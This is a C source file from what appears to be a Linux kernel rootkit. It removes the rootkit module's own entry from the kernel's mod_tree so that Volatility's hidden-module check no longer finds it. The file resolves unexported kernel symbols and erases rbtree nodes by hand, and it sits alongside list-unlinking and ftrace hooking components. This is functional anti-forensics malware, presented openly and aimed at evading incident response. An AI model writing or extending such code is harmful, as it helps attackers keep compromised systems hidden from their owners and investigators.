/* mod_tree removal — v6 F3.2 (HIGH RISK, attempt-capped at 3).
 *
 * mod_tree is the kernel's latch_tree_root of module address ranges,
 * used by __module_address()/__module_text_address(). Volatility's
 * linux.hidden_modules walks it to find modules missing from the module
 * list — which is exactly our hidden state. Removing our entry makes
 * the memory-forensics diff come up empty.
 *
 * PREREQUISITE (F3.1, done): all within_module() call sites now use
 * nch_self() (range check against our own recorded text range), so our
 * hooks no longer depend on mod_tree lookups for self-detection.
 *
 * Structure (kernel 6.8):
 *   struct latch_tree_root { seqcount_t seq; struct rb_root tree[2]; };
 *   struct mod_tree_node   { struct latch_tree_node node; struct module *mod; };
 *   struct latch_tree_node { struct rb_node node[2]; };
 * mod->mtn is our entry. latch_tree_remove() is NOT exported, so
 * we erase the rb_node from BOTH rb_trees manually.
 *
 * Risk: __module_address is used by oops unwinding, kallsyms, kprobes.
 * If offsets are wrong → panic. Guarded by:
 *   - resolve mod_tree via kallsyms (not hardcoded address)
 *   - skip erase when the node does not look linked (double-erase guard)
 *   - runs once from the deferred hide work (boot-time, low contention)
 */
#include "../include/core.h"
#include <linux/version.h>

#include "../include/hide_module.h"
#include "../ftrace/ftrace_helper.h"

/* rb_erase is EXPORTED — safe to call directly */
extern void rb_erase(struct rb_node *, struct rb_root *);

notrace static bool mod_tree_remove_self(void)
{
    static struct latch_tree_root *mod_tree_ptr;
    struct module *mod = THIS_MODULE;
    int i;

/* KERNEL_VERSION() may not be visible in every include order — compare
 * the raw value instead (6.4.0 == 393728). */

    if (!mod_tree_ptr) {
        mod_tree_ptr = (struct latch_tree_root *)resolve_sym("mod_tree");
        if (!mod_tree_ptr)
            return false;
    }

    /* erase our node from both copies of the rbtree */
    for (i = 0; i < 2; i++) {
        struct rb_root *root = &mod_tree_ptr->tree[i];
#ifdef NCH_HAVE_MOD_MEM
        struct rb_node *n = &mod->mem[MOD_TEXT].mtn.node.node[i];
#else
        /* < 6.4: the mod_tree node lives inside core_layout */
        struct rb_node *n = &mod->core_layout.mtn.node.node[i];
#endif

        /* double-erase guard: a node linked in this tree has a parent
         * (non-zero parent_color) or IS the tree root. Never-linked or
         * already-erased nodes read 0 and are not the root. */
        if (n->__rb_parent_color == 0 && root->rb_node != n)
            continue;
        rb_erase(n, root);
    }

    return true;
}

/* called from module_hide_current() after the list_del steps */
notrace void module_hide_mod_tree(void)
{
#if LINUX_VERSION_CODE < 393728
    return;   /* mod->mem[]/mtn do not exist before 6.4 */
#else
    mod_tree_remove_self();
#endif
}
